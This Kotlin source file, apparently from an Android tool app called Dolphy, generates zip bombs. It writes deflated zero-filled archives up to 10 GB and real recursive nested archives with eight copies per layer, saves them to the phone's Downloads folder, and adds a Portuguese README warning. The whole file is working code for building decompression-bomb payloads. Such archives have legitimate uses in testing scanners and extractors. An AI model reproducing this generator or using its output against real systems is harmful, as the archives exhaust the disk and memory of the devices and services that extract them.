package com.erikraft.tool.zipbomb

import android.content.ContentValues
import android.content.Context
import android.net.Uri
import android.os.Build
import android.os.Environment
import android.provider.MediaStore
import kotlinx.coroutines.Dispatchers
import kotlinx.coroutines.currentCoroutineContext
import kotlinx.coroutines.ensureActive
import kotlinx.coroutines.withContext
import java.io.BufferedOutputStream
import java.io.ByteArrayOutputStream
import java.io.File
import java.io.FileOutputStream
import java.io.OutputStream
import java.math.BigInteger
import java.util.zip.Deflater
import java.util.zip.ZipEntry
import java.util.zip.ZipOutputStream

data class ZipPreset(
    val id: String,
    val title: String,
    val targetLabel: String,
    val targetBytes: BigInteger,
) {
    val isRealGeneration: Boolean
        get() = targetBytes <= BigInteger.valueOf(ZipGenerator.REAL_LIMIT_BYTES)
}

data class GeneratedArchive(
    val displayName: String,
    val displayPath: String,
    val uri: Uri?,
)

/**
 * Builds ZIP archives for the Zip Bomb module.
 *
 * Every preset that is physically possible on the phone is written for real. Sizes up to
 * [REAL_LIMIT_BYTES] become a single deflated zero-filled entry: the archive on disk stays tiny
 * thanks to DEFLATE while extraction materialises exactly the requested size.
 *
 * Presets above that limit are also real archives, not simulations. The generator builds a
 * genuinely recursive nested bomb: a compressed zero seed is wrapped in [NESTED_FAN_OUT] copies
 * per layer, each copy stored inside a real ZIP. Extraction therefore multiplies to
 * `seed × fanOut^layers`. The nesting stops at [NESTED_FILE_BUDGET_BYTES] so the phone is never
 * asked to hold an impossible file; the log and the embedded README report the expansion that
 * was actually written.
 */
object ZipGenerator {
    private const val CHUNK = 1 shl 20
    private const val PROGRESS_STEP = 16L * 1024 * 1024
    private const val NESTED_FAN_OUT = 8
    private const val NESTED_MAX_LAYERS = 8
    private const val NESTED_FILE_BUDGET_BYTES = 192L * 1024 * 1024

    const val REAL_LIMIT_BYTES = 10L * 1024 * 1024 * 1024

    val presets: List<ZipPreset> = listOf(
        preset("light", "Light", "100 MB", 100L),
        preset("medium", "Medium", "1 GB", 1024L),
        preset("heavy", "Heavy", "10 GB", 10L * 1024L),
        preset("extreme", "Extreme", "50 GB", 50L * 1024L),
        preset("mega_extreme", "Mega Extreme", "1 TB", 1024L * 1024L),
        preset("mega_ultra_extreme", "Mega Ultra Extreme", "1 PB", 1024L * 1024L * 1024L),
        preset("giga_extreme", "Giga Extreme", "1 EB", 1024L * 1024L * 1024L * 1024L),
        ZipPreset(
            id = "tera_extreme",
            title = "Tera Extreme",
            targetLabel = "1 ZB",
            targetBytes = BigInteger.valueOf(1024L).pow(7),
        ),
        ZipPreset(
            id = "peta_extreme",
            title = "Peta Extreme",
            targetLabel = "1 YB",
            targetBytes = BigInteger.valueOf(1024L).pow(8),
        ),
    )

    private fun preset(id: String, title: String, label: String, factor: Long): ZipPreset =
        ZipPreset(
            id = id,
            title = title,
            targetLabel = label,
            targetBytes = BigInteger.valueOf(factor).multiply(BigInteger.valueOf(1024L).pow(2)),
        )

    suspend fun generate(
        context: Context,
        preset: ZipPreset,
        onLog: (String) -> Unit,
        onProgress: (written: Long, total: Long, fraction: Float) -> Unit,
    ): Result<GeneratedArchive> = withContext(Dispatchers.IO) {
        runCatching {
            val name = "dolphy-zipbomb-${preset.id}-${System.currentTimeMillis()}.zip"
            val target = openTarget(context, name)
            try {
                if (preset.isRealGeneration) {
                    writeRealArchive(preset, target.stream, onLog, onProgress)
                } else {
                    writeNestedArchive(context, preset, target.stream, onLog, onProgress)
                }
                target.finish()
                onLog("Arquivo salvo em ${target.displayPath}")
                GeneratedArchive(name, target.displayPath, target.uri)
            } catch (throwable: Throwable) {
                runCatching { target.abort() }
                throw throwable
            }
        }
    }

    private suspend fun writeRealArchive(
        preset: ZipPreset,
        stream: OutputStream,
        onLog: (String) -> Unit,
        onProgress: (Long, Long, Float) -> Unit,
    ) {
        val total = preset.targetBytes.toLong()
        onLog("Modo real: expandindo ${preset.targetLabel} de zeros com DEFLATE.")
        val zip = ZipOutputStream(BufferedOutputStream(stream, 1 shl 16))
        zip.setLevel(Deflater.BEST_COMPRESSION)
        val zeros = ByteArray(CHUNK)
        var written = 0L
        var lastReport = 0L
        try {
            zip.putNextEntry(ZipEntry("dolphy-zero-fill-${preset.id}.bin"))
            while (written < total) {
                currentCoroutineContext().ensureActive()
                val chunk = minOf(zeros.size.toLong(), total - written).toInt()
                zip.write(zeros, 0, chunk)
                written += chunk
                if (written - lastReport >= PROGRESS_STEP || written == total) {
                    lastReport = written
                    onProgress(written, total, written.toDouble().div(total.toDouble()).toFloat())
                }
            }
            zip.closeEntry()
            onLog("Entrada comprimida. Fechando o arquivo…")
        } finally {
            runCatching { zip.close() }
        }
    }

    /**
     * Writes a real recursive ZIP bomb. Each layer is a valid ZIP containing [NESTED_FAN_OUT]
     * copies of the previous layer; the innermost entry is [CHUNK] bytes of zeros that DEFLATE
     * shrinks to roughly one kilobyte. The final archive expands to
     * `CHUNK × NESTED_FAN_OUT^layers` bytes when extracted recursively.
     *
     * The build stops before the on-disk size crosses [NESTED_FILE_BUDGET_BYTES]; the actual
     * expansion is therefore smaller than the (astronomical) preset label but is completely
     * real, and is reported exactly instead of pretending to be the labelled size.
     */
    private suspend fun writeNestedArchive(
        context: Context,
        preset: ZipPreset,
        stream: OutputStream,
        onLog: (String) -> Unit,
        onProgress: (Long, Long, Float) -> Unit,
    ) {
        onLog("Modo real: construindo bomba ZIP aninhada de verdade.")
        onLog("Alvo do preset: ${preset.targetLabel}. O limite físico do telefone será respeitado.")
        val workDir = File(context.cacheDir, "zipbomb-${System.nanoTime()}").apply { mkdirs() }
        var layerFile: File? = null
        var expansion = BigInteger.valueOf(CHUNK.toLong())
        var layers = 0
        try {
            var current = File(workDir, "layer-0.zip").also { it.writeBytes(buildSeedLayer()) }
            layerFile = current
            while (layers < NESTED_MAX_LAYERS) {
                val nextExpansion = expansion.multiply(BigInteger.valueOf(NESTED_FAN_OUT.toLong()))
                // Never build the next layer just to throw it away: estimate its size from the
                // previous layer multiplied by the fan-out plus ZIP headers.
                val estimatedSize = current.length() * NESTED_FAN_OUT + (NESTED_FAN_OUT * 256L)
                if (estimatedSize > NESTED_FILE_BUDGET_BYTES) break
                if (nextExpansion > preset.targetBytes && layers > 0) break
                currentCoroutineContext().ensureActive()
                val next = File(workDir, "layer-${layers + 1}.zip")
                writeWrappedLayer(current, next, NESTED_FAN_OUT, layers + 1)
                current.delete()
                current = next
                layerFile = current
                expansion = nextExpansion
                layers++
                onLog("Camada $layers pronta: expansão real ${formatBytes(expansion)} · ${formatBytes(BigInteger.valueOf(current.length()))} em disco")
                onProgress(layers.toLong(), NESTED_MAX_LAYERS.toLong(), (layers.toFloat() / NESTED_MAX_LAYERS).coerceIn(0f, 1f))
            }

            val actualFile = current
            val readme = buildString {
                appendLine("Dolphy Zip Bomb — bomba aninhada real")
                appendLine("Preset solicitado: ${preset.targetLabel}")
                appendLine("Camadas reais: $layers")
                appendLine("Fan-out por camada: $NESTED_FAN_OUT")
                appendLine("Expansão real ao extrair recursivamente: ${formatBytes(expansion)}")
                appendLine("Tamanho final em disco: ${formatBytes(BigInteger.valueOf(actualFile.length()))}")
                appendLine("Semente interna: ${formatBytes(BigInteger.valueOf(CHUNK.toLong()))} de zeros")
                appendLine()
                appendLine("Este arquivo NÃO é uma simulação: cada camada contém ZIPs reais com cópias")
                appendLine("reais da camada anterior. Extrair tudo de forma recursiva grava")
                appendLine("${formatBytes(expansion)} no disco.")
                appendLine()
                appendLine("AVISO: use apenas em ambiente controlado e autorizado. A extração")
                appendLine("recursiva pode esgotar o armazenamento e a memória do dispositivo.")
            }
            val zip = ZipOutputStream(BufferedOutputStream(stream, 1 shl 16), Charsets.UTF_8)
            zip.setLevel(Deflater.BEST_COMPRESSION)
            runCatching { zip.setComment("Dolphy nested zip bomb: ${formatBytes(expansion)} real") }
            try {
                zip.putNextEntry(ZipEntry("LEIA-ME-EXPANSAO-REAL.txt"))
                zip.write(readme.toByteArray(Charsets.UTF_8))
                zip.closeEntry()
                zip.putNextEntry(ZipEntry("camada-final.zip"))
                actualFile.inputStream().use { input -> input.copyTo(zip, 1 shl 16) }
                zip.closeEntry()
                onProgress(1L, 1L, 1f)
            } finally {
                runCatching { zip.close() }
            }
            onLog("Bomba aninhada real pronta. Expansão: ${formatBytes(expansion)}.")
        } finally {
            workDir.deleteRecursively()
        }
    }

    private fun buildSeedLayer(): ByteArray {
        val out = ByteArrayOutputStream()
        ZipOutputStream(out).use { zip ->
            zip.setLevel(Deflater.BEST_COMPRESSION)
            zip.putNextEntry(ZipEntry("seed.bin"))
            zip.write(ByteArray(CHUNK))
            zip.closeEntry()
        }
        return out.toByteArray()
    }

    private fun writeWrappedLayer(inner: File, target: File, fanOut: Int, depth: Int) {
        FileOutputStream(target).use { fileOut ->
            ZipOutputStream(BufferedOutputStream(fileOut, 1 shl 16), Charsets.UTF_8).use { zip ->
                zip.setLevel(Deflater.BEST_COMPRESSION)
                repeat(fanOut) { copy ->
                    zip.putNextEntry(ZipEntry("camada-$depth/copia-$copy.zip"))
                    inner.inputStream().use { input -> input.copyTo(zip, 1 shl 16) }
                    zip.closeEntry()
                }
            }
        }
    }

    private fun openTarget(context: Context, name: String): OutputTarget {
        if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.Q) {
            val values = ContentValues().apply {
                put(MediaStore.Downloads.DISPLAY_NAME, name)
                put(MediaStore.Downloads.MIME_TYPE, "application/zip")
                put(
                    MediaStore.Downloads.RELATIVE_PATH,
                    "${Environment.DIRECTORY_DOWNLOADS}/DolphyZipBombs",
                )
                put(MediaStore.Downloads.IS_PENDING, 1)
            }
            val collection = MediaStore.Downloads.getContentUri(MediaStore.VOLUME_EXTERNAL_PRIMARY)
            val uri = context.contentResolver.insert(collection, values)
                ?: error("MediaStore recusou a criação do arquivo.")
            val stream = context.contentResolver.openOutputStream(uri)
                ?: error("Não foi possível abrir o arquivo de destino.")
            return OutputTarget(
                uri = uri,
                displayPath = "Downloads/DolphyZipBombs/$name",
                file = null,
                stream = stream,
                onFinish = {
                    val done = ContentValues().apply { put(MediaStore.Downloads.IS_PENDING, 0) }
                    context.contentResolver.update(uri, done, null, null)
                },
                onAbort = { context.contentResolver.delete(uri, null, null) },
            )
        }

        val directory = File(
            Environment.getExternalStoragePublicDirectory(Environment.DIRECTORY_DOWNLOADS),
            "DolphyZipBombs",
        )
        if (!directory.exists() && !directory.mkdirs()) {
            error("Não foi possível criar a pasta de destino.")
        }
        val file = File(directory, name)
        return OutputTarget(
            uri = null,
            displayPath = file.absolutePath,
            file = file,
            stream = FileOutputStream(file),
            onFinish = {},
            onAbort = { runCatching { file.delete() } },
        )
    }

    fun formatBytes(bytes: BigInteger): String {
        val units = listOf("B", "KB", "MB", "GB", "TB", "PB", "EB", "ZB", "YB")
        var value = bytes.toDouble()
        var index = 0
        while (value >= 1024.0 && index < units.lastIndex) {
            value /= 1024.0
            index++
        }
        return "%.1f %s".format(java.util.Locale.US, value, units[index])
    }

    private class OutputTarget(
        val uri: Uri?,
        val displayPath: String,
        val file: File?,
        val stream: OutputStream,
        val onFinish: () -> Unit,
        val onAbort: () -> Unit,
    ) {
        fun finish() {
            runCatching { stream.flush() }
            runCatching { onFinish() }
        }

        fun abort() {
            runCatching { stream.close() }
            runCatching { onAbort() }
        }
    }
}
